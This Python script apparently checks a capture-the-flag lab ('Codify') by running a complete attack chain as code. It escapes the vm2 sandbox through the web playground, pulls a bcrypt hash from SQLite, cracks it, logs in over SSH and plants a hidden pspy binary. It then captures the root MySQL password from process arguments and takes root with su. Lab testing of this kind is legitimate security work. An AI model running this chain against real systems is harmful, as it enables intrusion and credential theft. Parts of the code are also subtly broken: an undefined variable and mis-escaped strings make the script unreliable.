#!/usr/bin/env python3
"""Continuous player-side Codify HTTP -> vm2 -> SSH -> sudo process disclosure -> root."""
from __future__ import annotations

import hashlib
import json
import os
import re
import threading
import time
from pathlib import Path

import attack_chain


ROOT = Path(__file__).resolve().parents[3]
LAB = ROOT / "labs/codify"
FLAGS = json.loads((LAB / "flags/releases/1.0.0.json").read_text(encoding="utf-8"))["flags"]


def require(condition: bool, message: str) -> None:
    if not condition:
        raise AssertionError(message)


def main() -> None:
    # Begin with the public HTTP playground. No SSH credentials are supplied
    # to the attacker; the foothold must be recovered from the vulnerable app.
    identity = attack_chain.run_editor(attack_chain.upstream_payload("id -un"))
    require(identity.strip() == "svc", "the real vm2 3.9.16 escape did not execute as svc")
    print("PASS: public HTTP playground -> genuine vm2 3.9.16 sandbox escape as svc", flush=True)

    query = "sqlite3 /var/www/contact/tickets.db \"SELECT password FROM users WHERE username='joshua';\""
    hash_value = attack_chain.run_editor(attack_chain.upstream_payload(query)).strip()
    require(hash_value == attack_chain.EXPECTED_HASH, "Contact SQLite did not return the expected Joshua bcrypt hash")
    print("PASS: real Contact SQLite database yielded Joshua's bcrypt hash", flush=True)

    recovered = attack_chain.crack_hash(hash_value)
    require(recovered == attack_chain.JOSHUA_PASSWORD, "offline Hashcat result differs from the recovered password")
    print("PASS: offline Hashcat mode 3200 recovered the SSH credential", flush=True)

    client = attack_chain.connect_ssh(recovered)
    try:
        user_output, user_error, user_status = attack_chain.ssh_command(client, "cat /home/joshua/user.txt")
        require(user_status == 0 and user_output.strip() == FLAGS["user"],
                "SSH joshua did not return the exact User Flag: " + user_error[-500:])
        print("PASS: recovered credential -> SSH joshua -> exact User Flag", flush=True)

        listing, listing_error, listing_status = attack_chain.ssh_command(
            client, "sudo -S -p '' -l", password=recovered
        )
        require(listing_status == 0 and "/opt/scripts/mysql-backup.sh" in listing,
                "sudo does not authorize the intended backup script: " + listing_error[-500:])
        print("PASS: actual sudo policy authorizes the backup task", flush=True)

        # Observe the real mysql/mysqldump argv from an unprivileged SSH
        # session while the backup task runs. This is the intended disclosure;
        # do not read /root/.creds or the credential release manifest.
        pspy_path = Path(os.environ.get("PSPY_PATH", ""))
        require(pspy_path.is_file(), "pinned pspy binary is missing from the attacker test environment")
        sftp = client.open_sftp()
        sftp.put(str(pspy_path), "/tmp/.pspy64")
        sftp.close()
        client.exec_command("chmod 0700 /tmp/.pspy64 && rm -f /tmp/.pspy.log", timeout=10)

        monitor_command = "nohup /tmp/.pspy64 -p -i 1 > /tmp/.pspy.log 2>&1 </dev/null & echo $!"
        _monitor_stdin, monitor_stdout, _monitor_stderr = client.exec_command(monitor_command, timeout=10)
        monitor_pid_output = monitor_stdout.read()
        monitor_pid_text = monitor_pid_output.decode("utf-8", "replace") if hasattr(monitor_pid_output, "decode") else str(monitor_pid_output)
        monitor_pid = monitor_pid_text.strip().splitlines()[-1]
        require(monitor_pid.isdigit(), "could not start the unprivileged pspy process monitor: " + monitor_pid_text[-500:])

        ready_command = (
            "for i in $(seq 1 100); do "
            "grep -q 'Inotify watchers set up' /tmp/.pspy.log && exit 0; "
            "sleep 0.1; done; exit 1"
        )
        _ready_stdin, ready_stdout, _ready_stderr = client.exec_command(ready_command, timeout=15)
        ready_status = ready_stdout.channel.recv_exit_status()
        if ready_status != 0:
            _log_stdin, log_stdout, _log_stderr = client.exec_command("cat /tmp/.pspy.log 2>/dev/null || true", timeout=5)
            log_output = log_stdout.read()
            log_text = log_output.decode("utf-8", "replace") if hasattr(log_output, "decode") else str(log_output)
            raise RuntimeError("pspy did not initialize its unprivileged inotify watchers: " + log_text[-1200:])

        backup_stdin, backup_stdout, _backup_stderr = client.exec_command(
            "sudo -S -p '' /opt/scripts/mysql-backup.sh",
            get_pty=True,
            timeout=120,
        )
        backup_channel = backup_stdout.channel
        backup_stdin.write(recovered + "\n")
        backup_stdin.flush()

        prompt = b"Enter MySQL password for root:"
        backup_buffer = bytearray()
        prompt_deadline = time.time() + 20
        while prompt not in backup_buffer and time.time() < prompt_deadline:
            if backup_channel.recv_ready():
                backup_buffer.extend(backup_channel.recv(4096))
            elif backup_channel.exit_status_ready():
                break
            else:
                time.sleep(0.05)
        require(
            prompt in backup_buffer,
            "backup script did not reach its MySQL password prompt after sudo authentication: "
            + backup_buffer.decode("utf-8", "replace")[-1200:],
        )

        # sudo flushes pending terminal input after its own password check.
        backup_stdin.write("*\n")
        backup_stdin.flush()
        backup_channel.shutdown_write()

        backup_deadline = time.time() + 120
        while not backup_channel.exit_status_ready() and time.time() < backup_deadline:
            if backup_channel.recv_ready():
                backup_buffer.extend(backup_channel.recv(4096))
            else:
                time.sleep(0.05)
        require(backup_channel.exit_status_ready(), "the database backup command exceeded its 120-second limit")
        while backup_channel.recv_ready():
            backup_buffer.extend(backup_channel.recv(4096))
        backup_status = backup_channel.recv_exit_status()
        backup_output = backup_buffer.decode("utf-8", "replace")
        require(
            backup_status == 0
            and "Password confirmed!" in backup_output
            and "All databases backed up successfully!" in backup_output,
            "the real backup task did not complete: " + backup_output[-1600:],
        )

        time.sleep(0.5)
        _stop_stdin, stop_stdout, _stop_stderr = client.exec_command(
            "kill " + monitor_pid + " 2>/dev/null || true; sleep 0.1; cat /tmp/.pspy.log 2>/dev/null || true",
            timeout=10,
        )
        pspy_output = stop_stdout.read()
        pspy_log = pspy_output.decode("utf-8", "replace") if hasattr(pspy_output, "decode") else str(pspy_output)
        client.exec_command("rm -f /tmp/.pspy64 /tmp/.pspy.log", timeout=5)

        database_commands = [
            line for line in pspy_log.splitlines()
            if "CMD: UID=0" in line
            and re.search(r"\b(mysql|mysqldump|mariadb|mariadb-dump)\b", line)
        ]
        passwords = []
        for line in database_commands:
            match = re.search(r"(?:^|\s)-p([^\s]+)", line)
            if match:
                passwords.append(match.group(1))
        require(
            passwords,
            "pspy did not observe a root MySQL client password argument: " + pspy_log[-1600:],
        )
        recovered_root = passwords[0]
        require(
            all(value == recovered_root for value in passwords),
            "mysql and mysqldump exposed inconsistent credentials",
        )
        print("PSPY_CAPTURED_DATABASE_CLIENTS=" + str(len(passwords)), flush=True)
        print("PASS: real backup execution exposed the attached -p credential in process arguments", flush=True)

        redacted_arguments = re.sub(r"(-p)[^\\s]+", r"\\1[REDACTED]", arguments)
        observed_digest = hashlib.sha256(recovered_root.encode()).hexdigest()[:12]
        expected_digest = hashlib.sha256(attack_chain.ROOT_PASSWORD.encode()).hexdigest()[:12]
        print("OBSERVED_MYSQL_ARGV=" + redacted_arguments[:2000], flush=True)
        print(
            "OBSERVED_PASSWORD_LENGTH="
            + str(len(recovered_root))
            + " SHA256="
            + observed_digest
            + " EXPECTED_LENGTH="
            + str(len(attack_chain.ROOT_PASSWORD))
            + " EXPECTED_SHA256="
            + expected_digest,
            flush=True,
        )
        require(
            recovered_root == attack_chain.ROOT_PASSWORD,
            "the password observed in the MySQL process arguments did not match the root credential",
        )

        # su reads its password from the controlling TTY, not a pipe.
        root_stdin, root_stdout, _root_stderr = client.exec_command(
            "su - root -c 'id -u && cat /root/root.txt'",
            get_pty=True,
            timeout=30,
        )
        root_channel = root_stdout.channel
        root_buffer = bytearray()
        prompt_deadline = time.time() + 15
        while b"Password:" not in root_buffer and time.time() < prompt_deadline:
            if root_channel.recv_ready():
                root_buffer.extend(root_channel.recv(4096))
            elif root_channel.exit_status_ready():
                break
            else:
                time.sleep(0.05)
        require(
            b"Password:" in root_buffer,
            "su did not request the recovered root credential: " + root_buffer.decode("utf-8", "replace")[-500:],
        )
        root_stdin.write(recovered_root + "\\n")
        root_stdin.flush()
        root_channel.shutdown_write()
        root_deadline = time.time() + 20
        while not root_channel.exit_status_ready() and time.time() < root_deadline:
            if root_channel.recv_ready():
                root_buffer.extend(root_channel.recv(4096))
            else:
                time.sleep(0.05)
        require(root_channel.exit_status_ready(), "su root command did not finish within 20 seconds")
        while root_channel.recv_ready():
            root_buffer.extend(root_channel.recv(4096))
        root_status = root_channel.recv_exit_status()
        root_output = root_buffer.decode("utf-8", "replace")
        lines = [line.strip() for line in root_output.splitlines() if line.strip()]
        require(
            root_status == 0 and "0" in lines and FLAGS["root"] in lines,
            "recovered process argument did not authenticate root or return the exact Root Flag: " + root_output[-800:],
        )
        print("PASS: recovered process argument -> local root credential reuse -> exact Root Flag", flush=True)
    finally:
        client.close()

    print("CODIFY_CONTINUOUS_PLAYER_FULL_CHAIN=PASS", flush=True)


if __name__ == "__main__":
    main()
